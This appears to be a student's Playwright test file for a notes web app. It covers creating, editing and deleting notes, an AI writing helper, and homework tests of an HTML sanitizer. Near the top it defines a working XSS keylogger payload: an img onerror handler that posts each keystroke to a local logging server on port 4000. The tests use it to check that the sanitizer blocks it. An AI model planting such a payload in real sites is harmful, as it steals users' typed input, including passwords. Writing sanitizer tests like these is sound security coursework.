import { expect, test } from '@playwright/test';
import * as fs from 'fs';
import * as path from 'path';
import { fileURLToPath } from 'url';


const __filename = fileURLToPath(import.meta.url);
const __dirname = path.dirname(__filename);

const CLIENT_URL = 'http://127.0.0.1:3000'; 

// Configurations for HW4 
// Path to the log file 
const KEYLOG_PATH = path.join(__dirname, '../../keylog.txt'); 

// The malicious XSS payload (keylogger)
const XSS_PAYLOAD = '<img src="x" onerror="document.addEventListener(\'keydown\', (e) => { fetch(\'http://127.0.0.1:4000/log\', { method: \'POST\', body: e.key }) })" />';

// Helper functions for the keylog file
function clearKeylog() {
  if (fs.existsSync(KEYLOG_PATH)) {
    fs.writeFileSync(KEYLOG_PATH, '');
  }
}

function readKeylog() {
  if (fs.existsSync(KEYLOG_PATH)) {
    return fs.readFileSync(KEYLOG_PATH, 'utf-8');
  }
  return '';
}
test.describe('Frontend Note App Playwright Tests (HW3 + HW4)', () => {

  test.beforeEach(async ({ page }) => {
    // Clear the keylog file before each test to start fresh
    clearKeylog();
    await page.goto(CLIENT_URL);
  });

  async function registerAndLogin(page: any) {
    const uniqueUser = `pw_${Date.now()}_${Math.floor(Math.random() * 1000)}`;
    
    await page.goto(`${CLIENT_URL}/create-user`);
    await page.locator('[data-testid="create_user_form_name"]').fill('PW User');
    await page.locator('[data-testid="create_user_form_email"]').fill(`${uniqueUser}@test.com`);
    await page.locator('[data-testid="create_user_form_username"]').fill(uniqueUser);
    await page.locator('[data-testid="create_user_form_password"]').fill('123456');
    await page.locator('[data-testid="create_user_form_create_user"]').click();
    await expect(page.locator('[data-testid="go_to_login_button"]')).toBeVisible();

    await page.locator('[data-testid="go_to_login_button"]').click();
    await page.locator('[data-testid="login_form_username"]').fill(uniqueUser);
    await page.locator('[data-testid="login_form_password"]').fill('123456');
    await page.locator('[data-testid="login_form_login"]').click();
    await expect(page.locator('[data-testid="logout"]')).toBeVisible();
  }

  
  //   HW3 Tests
  
  test('should create a new note', async ({ page }) => {
    test.setTimeout(30000);
    await registerAndLogin(page); 
    
    await page.locator('button[name="add_new_note"]').click();
    await page.locator('textarea[name="text_input_new_note"]').fill('Playwright content');
    await page.locator('button[name="text_input_save_new_note"]').click();
    await expect(page.locator('.notification')).toHaveText('Added a new note');
  });

  test('should read/display notes with data-testid', async ({ page }) => {
    const note = page.locator('.note[data-testid]').first();
    await expect(note).toBeVisible();
  });

  test('should update a note', async ({ page }) => {
    await registerAndLogin(page); 
    
    await page.locator('button[name="add_new_note"]').click();
    await page.locator('textarea[name="text_input_new_note"]').fill('Note to update');
    await page.locator('button[name="text_input_save_new_note"]').click();
    await expect(page.locator('.notification')).toHaveText('Added a new note');

    const firstNote = page.locator('.note[data-testid]').first();
    const noteId = await firstNote.getAttribute('data-testid');
    
    await page.locator(`[data-testid="edit-${noteId}"]`).click();
    await page.locator(`[data-testid="text_input-${noteId}"]`).fill('Updated playwright content');
    await page.locator(`[data-testid="text_input_save-${noteId}"]`).click();
    await expect(page.locator('.notification')).toHaveText('Note updated');
  });

  test('should delete a note', async ({ page }) => {
    await registerAndLogin(page); 
    
    await page.locator('button[name="add_new_note"]').click();
    await page.locator('textarea[name="text_input_new_note"]').fill('Note to delete');
    await page.locator('button[name="text_input_save_new_note"]').click();
    await expect(page.locator('.notification')).toHaveText('Added a new note');

    const firstNote = page.locator('.note[data-testid]').first();
    const noteId = await firstNote.getAttribute('data-testid');
    
    await page.locator(`[data-testid="delete-${noteId}"]`).click();
    await expect(page.locator('.notification')).toHaveText('Note deleted');
  });

  test('AI Assistant flow: login, open form, and generate text', async ({ page }) => {
    test.setTimeout(60000);
    await registerAndLogin(page); 

    await page.locator('button[name="add_new_note"]').click();
    
    const noteInput = page.locator('textarea[name="text_input_new_note"]');
    await noteInput.fill('');
    
    await page.locator('[data-testid="help_me_write"]').click();
    await page.locator('[data-testid="help_me_write_prompt"]').fill('Say hello in one short sentence.');
    await page.locator('[data-testid="help_me_write_submit"]').click();
    
    await expect(noteInput).not.toBeEmpty({ timeout: 30000 });
  });

  
  //   HW4 Tests (XSS & Sanitizer)

  test('Rich-text rendering is preserved', async ({ page }) => {
    await registerAndLogin(page); 

    await page.locator('button[name="add_new_note"]').click();
    // Create a note with HTML tags
    await page.locator('textarea[name="text_input_new_note"]').fill('Hello <b>world</b>');
    await page.locator('button[name="text_input_save_new_note"]').click();
    
    await expect(page.locator('.notification')).toHaveText('Added a new note');

    // Verify that the HTML was rendered correctly (not just as plain text)
    const noteBody = page.locator('[data-testid="note_body"]').first();
    const innerHTML = await noteBody.innerHTML();
    expect(innerHTML).toContain('<b>world</b>');
  });

  test('XSS works when sanitizer is OFF', async ({ page }) => {
    await registerAndLogin(page); 
    
    // 1. Turn OFF the sanitizer
    const toggleBtn = page.getByTestId('sanitizer_toggle');
    await toggleBtn.click();
    await expect(toggleBtn).toHaveText('Sanitizer: OFF');

    // 2. Create the malicious note
    await page.locator('button[name="add_new_note"]').click();
    await page.locator('textarea[name="text_input_new_note"]').fill(XSS_PAYLOAD);
    await page.locator('button[name="text_input_save_new_note"]').click();
    
    await page.waitForTimeout(1000); // Wait for the DOM to render

    // 3. Simulate user typing
    await page.keyboard.press('h');
    await page.keyboard.press('a');
    await page.keyboard.press('c');
    await page.keyboard.press('k');
    
    await page.waitForTimeout(1000); // Wait for fetch requests to reach port 4000

    // 4. Verify that the keylog file has captured the keystrokes
    const logContent = readKeylog();
    expect(logContent.length).toBeGreaterThan(0);
    expect(logContent).toContain('h');
  });

  test('XSS is blocked when sanitizer is ON', async ({ page }) => {
    await registerAndLogin(page); 
    
    // Default state is ON, verify it
    const toggleBtn = page.getByTestId('sanitizer_toggle');
    await expect(toggleBtn).toHaveText('Sanitizer: ON');

    // 1. Create the malicious note
    await page.locator('button[name="add_new_note"]').click();
    await page.locator('textarea[name="text_input_new_note"]').fill(XSS_PAYLOAD);
    await page.locator('button[name="text_input_save_new_note"]').click();
    
    await page.waitForTimeout(1000);

    // 2. Simulate user typing
    await page.keyboard.press('s');
    await page.keyboard.press('a');
    await page.keyboard.press('f');
    await page.keyboard.press('e');
    
    await page.waitForTimeout(1000);

    // 3. Verify that the keylog file remains completely empty
    const logContent = readKeylog();
    expect(logContent.trim()).toBe(''); 
  });

});